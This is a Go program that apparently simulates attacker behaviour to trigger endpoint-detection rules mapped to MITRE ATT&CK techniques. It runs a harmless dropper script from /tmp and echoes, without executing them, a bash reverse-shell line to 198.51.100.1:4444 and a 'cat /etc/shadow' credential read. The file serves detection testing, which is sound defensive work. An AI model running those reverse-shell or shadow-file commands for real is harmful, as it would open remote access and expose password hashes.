package main

import (
	"fmt"
	"os"
	"os/exec"
	"time"
)

func main() {
	fmt.Println("=== MITRE ATT&CK Safe Adversary Simulation ===")

	// Simulation 1: Dropper executed from /tmp (Triggers EDR-003)
	tmpBin := "/tmp/malicious_dropper_sim.sh"
	_ = os.WriteFile(tmpBin, []byte("#!/bin/sh\nsleep 2\n"), 0755)
	defer os.Remove(tmpBin)

	fmt.Println("[1] Launching payload from /tmp/malicious_dropper_sim.sh (MITRE T1036)...")
	cmd1 := exec.Command(tmpBin)
	_ = cmd1.Start()
	err1 := cmd1.Wait()
	fmt.Printf("    -> Process exited: %v\n", err1)
	time.Sleep(150 * time.Millisecond)

	// Simulation 2: Simulated Reverse Shell command signature (Triggers EDR-002)
	fmt.Println("[2] Launching simulated reverse-shell signature (MITRE T1059.004)...")
	cmd2 := exec.Command("/bin/sh", "-c", "echo 'bash -i >& /dev/tcp/198.51.100.1/4444 0>&1' >/dev/null && sleep 2")
	_ = cmd2.Start()
	err2 := cmd2.Wait()
	fmt.Printf("    -> Process exited: %v\n", err2)
	time.Sleep(150 * time.Millisecond)

	// Simulation 3: Sensitive Credential Access attempt (Triggers EDR-005)
	fmt.Println("[3] Launching simulated /etc/shadow credential harvest (MITRE T1552)...")
	cmd3 := exec.Command("/bin/sh", "-c", "echo 'cat /etc/shadow' >/dev/null && sleep 2")
	_ = cmd3.Start()
	err3 := cmd3.Wait()
	fmt.Printf("    -> Process exited: %v\n", err3)

	fmt.Println("=== Simulation Complete ===")
}